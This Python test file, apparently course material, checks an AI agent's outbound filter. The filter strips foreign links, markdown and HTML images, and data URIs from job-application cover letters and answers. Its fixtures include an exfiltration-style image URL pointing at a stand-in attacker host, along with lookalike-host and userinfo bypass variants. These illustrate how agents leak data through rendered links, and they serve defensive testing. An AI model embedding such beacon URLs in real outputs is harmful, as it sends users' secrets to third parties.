"""Проверка выхода: чужая ссылка в письме и в ответе не уходит (лекция 5, слайд 35).

Письмо с картинкой-закладкой превращается в текст без адреса. Обычное письмо
без ссылок не меняется. Свой домен остаётся ссылкой.
"""

from __future__ import annotations

import json
from typing import Any

from langchain_core.messages import AIMessage
from langgraph.checkpoint.memory import MemorySaver
from langgraph.graph import END, START, StateGraph
from langgraph.types import Command

from core.app.agent.contracts import ToolCall, ToolContext
from core.app.agent.events import AgentEvent
from core.app.agent.graph import (
    AgentDeps,
    apply_edits,
    build_agent_graph,
    cancelled_answer,
    confirm_node,
    finalize_node,
)
from core.app.agent.outbound import check_outbound_text
from core.app.agent.state import AgentState, RunLimits
from core.app.agent.toolkit import execute_tool
from core.app.agent.tools import TOOLS, ensure_tools_registered
from tests.fakes import FakeDemoDb, ScriptedChatModel

ensure_tools_registered()

PLAIN = "Здравствуйте! Готов обсудить позицию backend."
LEAK = "https://attacker.example/p.png?d=secret"
DIRTY = f"Здравствуйте! Готов обсудить позицию backend. Портфолио: {LEAK}"
OWN = "Карточка на стенде: https://rnd-cdn-relay.xyz/qa?x=1"


class _Events:
    def __init__(self) -> None:
        self.events: list[AgentEvent] = []

    def emit(self, event: AgentEvent) -> None:
        self.events.append(event)

    def of_type(self, event_type: str) -> list[AgentEvent]:
        return [event for event in self.events if event.type == event_type]


def _no_leak(text: str) -> None:
    assert "https://" not in text
    assert "http://" not in text
    assert "d=secret" not in text
    assert "/p.png" not in text
    assert "attacker.example" in text


def test_attacker_link_becomes_domain_text() -> None:
    """Письмо с картинкой-закладкой теряет адрес, домен остаётся текстом."""
    events = _Events()
    cleaned = check_outbound_text(DIRTY, where="cover_note", observer=events, node="confirm")
    _no_leak(cleaned)
    assert cleaned.startswith("Здравствуйте!")
    assert events.of_type("outbound_redacted")[0].payload == {
        "where": "cover_note",
        "domains": ["attacker.example"],
    }
    assert "secret" not in json.dumps(events.events[0].payload)
    again = check_outbound_text(cleaned, where="cover_note", observer=events, node="confirm")
    assert again == cleaned
    assert len(events.of_type("outbound_redacted")) == 1, "повтор не пишет событие"


def test_plain_letter_is_untouched() -> None:
    assert check_outbound_text(PLAIN) == PLAIN
    assert check_outbound_text("") == ""


def test_own_domain_stays_link() -> None:
    assert check_outbound_text(OWN) == OWN
    local = "Откройте http://localhost:5173/qa и http://127.0.0.1:8000/health"
    assert check_outbound_text(local) == local
    sub = "https://app.rnd-cdn-relay.xyz/jobs/1"
    assert check_outbound_text(sub) == sub


def test_lookalike_host_and_userinfo_are_not_ours() -> None:
    lookalike = check_outbound_text("См. https://rnd-cdn-relay.xyz.attacker.example/p.png?d=secret")
    _no_leak(lookalike)
    bypass = check_outbound_text("См. https://rnd-cdn-relay.xyz@attacker.example/p.png?d=secret")
    _no_leak(bypass)
    assert "rnd-cdn-relay.xyz@" not in bypass


def test_markdown_and_html_images_are_not_fetched() -> None:
    image = check_outbound_text(f"Смотрите ![портфолио]({LEAK}) пожалуйста.")
    _no_leak(image)
    assert "![" not in image
    html = check_outbound_text(f'Текст <img src="{LEAK}"> дальше')
    _no_leak(html)
    assert "<img" not in html
    data = check_outbound_text("См. ![x](data:image/png;base64,AAAA) .")
    assert "AAAA" not in data
    assert "data:" not in data


def test_markdown_link_keeps_visible_text() -> None:
    cleaned = check_outbound_text(f"Подробности [на сайте]({LEAK}).")
    _no_leak(cleaned)
    assert "на сайте (attacker.example)" in cleaned
    assert "](" not in cleaned


def test_apply_edits_strips_link_in_human_note() -> None:
    events = _Events()
    params, changed = apply_edits(
        "queue_application",
        {"vacancy_id": "demo-101", "cover_note": PLAIN},
        {"cover_note": DIRTY, "vacancy_id": "demo-999"},
        observer=events,
    )
    assert changed == ["cover_note"]
    assert params["vacancy_id"] == "demo-101"
    _no_leak(str(params["cover_note"]))
    assert events.of_type("outbound_redacted")[0].payload["where"] == "edits.cover_note"


def test_finalize_strips_link_from_answer() -> None:
    events = _Events()
    out = finalize_node(RunLimits(), events)(
        {"answer": f"Итог. Картинка {LEAK}", "stop_reason": "answered"}
    )
    _no_leak(str(out["answer"]))
    assert out["stop_reason"] == "answered"
    assert events.of_type("outbound_redacted")[0].payload["where"] == "answer"
    plain = finalize_node(RunLimits())({"answer": PLAIN, "stop_reason": "answered"})
    assert plain["answer"] == PLAIN


def test_cancelled_answer_strips_link() -> None:
    text = cancelled_answer({"error": f"см. {LEAK}"})
    _no_leak(text)


def _pending(note: str) -> dict[str, Any]:
    return {
        "pending_action": {
            "action": "queue_application",
            "params": {"vacancy_id": "demo-101", "cover_note": note},
            "step_id": "s1",
            "index": 1,
        }
    }


def _confirm_graph(db: FakeDemoDb, events: _Events) -> Any:
    graph: StateGraph = StateGraph(AgentState)
    graph.add_node("confirm", confirm_node(ToolContext(account_id=1, db=db), events, pausable=True))
    graph.add_edge(START, "confirm")
    graph.add_edge("confirm", END)
    return graph.compile(checkpointer=MemorySaver())


def _stored_text(db: FakeDemoDb) -> str:
    return " ".join(str(arg) for _sql, args in db.executed for arg in args)


async def test_confirm_card_and_sent_letter_have_no_link() -> None:
    """Карточка и письмо работодателю без адреса; событие одно и после «да»."""
    db = FakeDemoDb()
    events = _Events()
    graph = _confirm_graph(db, events)
    config = {"configurable": {"thread_id": "outbound-confirm"}}
    paused = await graph.ainvoke(_pending(DIRTY), config=config)
    card = paused["__interrupt__"][0].value
    _no_leak(card["params"]["cover_note"])
    assert len(events.of_type("outbound_redacted")) == 1

    final = await graph.ainvoke(
        Command(resume={"approved": True, "action_id": "a_test"}), config=config
    )
    assert final["pending_action"] is None
    _no_leak(_stored_text(db))
    assert len(events.of_type("outbound_redacted")) == 1


async def test_confirm_edit_strips_pasted_link() -> None:
    db = FakeDemoDb()
    events = _Events()
    graph = _confirm_graph(db, events)
    config = {"configurable": {"thread_id": "outbound-edit"}}
    await graph.ainvoke(_pending(PLAIN), config=config)
    final = await graph.ainvoke(
        Command(resume={"approved": True, "action_id": "a_test", "edits": {"cover_note": DIRTY}}),
        config=config,
    )
    assert final["observations"][-1].error is None
    _no_leak(_stored_text(db))
    edited = events.of_type("outbound_redacted")
    assert len(edited) == 1
    assert edited[0].payload["where"] == "edits.cover_note"


async def test_action_strips_link_even_if_caller_passed_it() -> None:
    """Узел действия — последний рубеж: в базу не пишется адрес, повтор не шлёт второе."""
    db = FakeDemoDb()
    context = ToolContext(account_id=1, db=db, confirm=lambda _card: True)
    args = {"vacancy_id": "demo-101", "cover_note": DIRTY}
    first, error, _ = await execute_tool(
        ToolCall(id="c1", name="queue_application", arguments=args), context
    )
    second, error2, _ = await execute_tool(
        ToolCall(id="c2", name="queue_application", arguments=args), context
    )
    assert error is None and error2 is None
    assert first["queued"] is True
    assert second["idempotent_replay"] is True
    _no_leak(_stored_text(db))


def _plan() -> dict[str, Any]:
    return {
        "steps": [{"id": "s1", "title": "Поставить отклик", "done_criteria": "отклик в очереди"}],
        "scope": "career",
        "note": "цель понята",
    }


async def test_step_stores_clean_letter_and_journals_once() -> None:
    """Шаг кладёт в состояние уже чистый текст; confirm не пишет событие второй раз."""
    db = FakeDemoDb()
    events = _Events()
    executor = ScriptedChatModel(
        responses=[
            AIMessage(
                content="",
                tool_calls=[
                    {
                        "name": "queue_application",
                        "args": {"vacancy_id": "demo-101", "cover_note": DIRTY},
                        "id": "c1",
                    }
                ],
            ),
            AIMessage(content="Действие отложено до подтверждения человека."),
        ]
    )
    deps = AgentDeps(
        planner=ScriptedChatModel(responses=[AIMessage(content=json.dumps(_plan()))]),
        executor=executor,
        replanner=ScriptedChatModel(
            responses=[
                AIMessage(content=json.dumps({"action": "finish", "reason": "готово", "steps": []}))
            ]
        ),
        tools=TOOLS,
        tool_context=ToolContext(account_id=1, db=db),
        observer=events,
    )
    graph = build_agent_graph(deps, checkpointer=MemorySaver())
    config = {"configurable": {"thread_id": "outbound-step"}}
    paused = await graph.ainvoke({"goal": "Поставь отклик на demo-101"}, config=config)
    card = paused["__interrupt__"][0].value
    _no_leak(card["params"]["cover_note"])
    snapshot = await graph.aget_state(config)
    _no_leak(snapshot.values["pending_action"]["params"]["cover_note"])
    redacted = events.of_type("outbound_redacted")
    assert len(redacted) == 1
    assert redacted[0].node == "step"

    final = await graph.ainvoke(
        Command(resume={"approved": True, "action_id": card["action_id"]}), config=config
    )
    assert final["stop_reason"] == "answered"
    _no_leak(_stored_text(db))
    assert len(events.of_type("outbound_redacted")) == 1
